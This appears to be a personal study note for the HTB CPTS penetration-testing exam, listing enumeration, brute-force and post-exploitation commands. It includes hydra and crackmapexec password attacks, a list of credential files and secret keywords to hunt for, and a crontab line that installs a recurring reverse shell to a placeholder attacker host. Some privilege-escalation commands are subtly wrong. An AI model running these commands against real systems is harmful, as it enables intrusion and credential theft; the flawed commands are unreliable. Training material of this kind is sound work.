```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Discovery & Enumeration"
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# HTB CPTS Prep Notes: Discovery & Enumeration

> **🎯 Objective:** Conduct thorough reconnaissance and enumeration to gather information about the target environment.

---

## 📋 Overview

The objective of this phase is to identify potential targets, services, and vulnerabilities within a network. This involves scanning for open ports, identifying running services, and gathering sensitive data that could be used in further stages of penetration testing.

**Key Concepts:**
- Network Scanning
- Service Enumeration
- Data Collection

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV -oN nmap/all_ports.txt <TARGET_IP>
```

### Service-Specific Enumeration
```bash
nmap --script vuln -p80,443 <TARGET_IP>
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP> -t 15
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Open SMB Ports | Unauthorized access to files and services | High |
| Weak SSH Passwords | Easy compromise of server accounts | Medium |
| Outdated Web Applications | Exploitable vulnerabilities in software | Critical |

### Misconfiguration Checklist
- [ ] Unencrypted sensitive data stored on disk.
- [ ] Default credentials used for critical services.
- [ ] Insecure file permissions allowing read access to all users.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SMB Weak Passwords
```bash
crackmapexec smb <TARGET_IP> -u admin -p 'password'
```

### Attack Vector 2: Outdated Web Applications
```bash
nmap --script vuln -p80,443 <TARGET_IP>
wpscan --url http://<TARGET_IP>/ --enumerate u
```

### Attack Vector 3: SSH Default Credentials
```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP> -t 15
sshpass -p 'password' ssh root@<TARGET_IP>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
find / -name '*suid*' 2>/dev/null
grep -r "UID=" /etc/
```

### Persistence & Lateral Movement
```bash
crontab -e
echo "* * * * * /bin/bash -c 'exec bash -i >& /dev/tcp/<ATTACKER_IP>/<PORT> 0>&1'" | crontab -
ssh-copy-id <TARGET_USER>@<TARGET_IP>
```

---

## 🗺️ Exam Mental Model

```text
Discovery & Enumeration -> Network Scanning -> Service Enumeration -> Data Collection
```

> [!SUCCESS] Discovery & Enumeration Rule of Thumb
> Always start with a thorough network scan before diving into service-specific enumeration.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SMB Weak Passwords | Monitor failed login attempts | Enforce strong password policies and use multi-factor authentication. |
| Outdated Web Applications | Regularly update software and apply patches | Use automated tools to check for vulnerabilities and deploy security updates promptly. |
| SSH Default Credentials | Implement strict access controls | Disable unused accounts, enforce strong passwords, and monitor unauthorized access attempts. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Conduct a comprehensive network scan before proceeding to service enumeration.
> 2. Use automated tools for vulnerability identification and exploit development.
> 3. Ensure sensitive data is encrypted and stored securely.

---

## 🔗 Related Topics

- [[Network Scanning]]
- [[Service Enumeration]]
- [[Vulnerability Identification]]

---

## 🧪 Practice

- [ ] HTB Room: `discovery`
- [ ] CTF Challenge: `capture-the-flag-challenge`
- [ ] Reproduce exploit manually without tools
```